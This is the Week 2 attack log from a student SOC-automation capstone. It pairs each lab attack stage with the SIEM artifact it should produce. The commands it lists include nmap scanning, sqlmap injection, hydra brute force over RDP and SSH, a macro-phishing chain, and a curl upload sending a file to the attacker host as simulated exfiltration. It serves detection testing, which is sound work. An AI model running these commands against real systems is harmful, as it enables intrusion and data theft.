# Attack Log (Started Week 2)

**Author:** Member 5 — Attack Simulation Engineer (Red Team)
**Project:** AI-Assisted SOC Automation Capstone

> This log is the authoritative, timestamped record of every attacker action run in the lab. It is
> handed to Member 6 (IR Lead) at the end of Week 4 as ground truth for the incident timeline. Times
> are placeholders here — fill in real timestamps as each stage is actually run in the rebuilt
> environment; the structure and fields below are final.

## Log Format

| Field | Meaning |
|---|---|
| `Timestamp` | Local time the command was executed, HH:MM:SS |
| `Stage` | Kill chain stage number / name from `Scenario_Document.md` |
| `Source` | Attacker host and process |
| `Target` | Victim host |
| `Command` | Exact command run |
| `Expected Artifact` | Log/event the SIEM should produce |
| `Result` | Confirmed / Partial / Not detected |

## Week 2 — Per-Stage Test Runs

| Timestamp | Stage | Source | Target | Command | Expected Artifact | Result |
|---|---|---|---|---|---|---|
| `YYYY-MM-DD HH:MM:SS` | 1. Recon | KALI-ATK | WIN-VICTIM, UBU-DVWA | `nmap -sS -sV -O 192.168.56.20 192.168.56.30` | None (baseline) | N/A |
| `YYYY-MM-DD HH:MM:SS` | 2. Web Attack | KALI-ATK | UBU-DVWA | `sqlmap -u "http://192.168.56.30/vulnerabilities/sqli/..." --batch --dbs` | Apache access log (filebeat-*) | Confirmed |
| `YYYY-MM-DD HH:MM:SS` | 3. Brute Force (Windows) | KALI-ATK | WIN-VICTIM | `hydra -l soc-test -P rockyou-sample.txt rdp://192.168.56.20` | Event ID 4625 x6, Rule 1 alert | Confirmed |
| `YYYY-MM-DD HH:MM:SS` | 3b. Brute Force (Linux, secondary) | KALI-ATK | UBU-DVWA | `hydra -l soc-test -P rockyou-sample.txt ssh://192.168.56.30` | `system.auth.ssh.event: Failed` | Confirmed (no rule covers it yet) |
| `YYYY-MM-DD HH:MM:SS` | 4. Execution | WIN-VICTIM (local) | WIN-VICTIM | `Invoke-AtomicTest T1204.002 -TestNumbers 1` | Sysmon EID 1 from C:\Temp, Rule 3 alert | Confirmed |
| `YYYY-MM-DD HH:MM:SS` | 5. Exfiltration | WIN-VICTIM | KALI-ATK | `curl -T test_payload_60mb.bin ftp://192.168.56.10/incoming/` | Sysmon EID 3, `network.bytes` ≥ 50MB, Rule 4 alert | Partial — `network.bytes` not populated, see blocker log |
| `YYYY-MM-DD HH:MM:SS` | 6. Phishing | KALI-ATK (GoPhish) → WIN-VICTIM | WIN-VICTIM | GoPhish campaign → `macro_test.docm` opened → `powershell.exe` spawned | Sysmon EID 1, parent WINWORD.EXE, Rule 2 alert | Confirmed |

## Open Items Carried to Week 3

See `Tested_Attack_Stages.md` §9 (Summary of Blockers) — the exfiltration field gap and the missing
SQLi rule need to be resolved or formally accepted as known gaps before the Week 4 full run.

---
*Started: Week 2 — to be completed in `week4/Attack_Log_Final.md`*
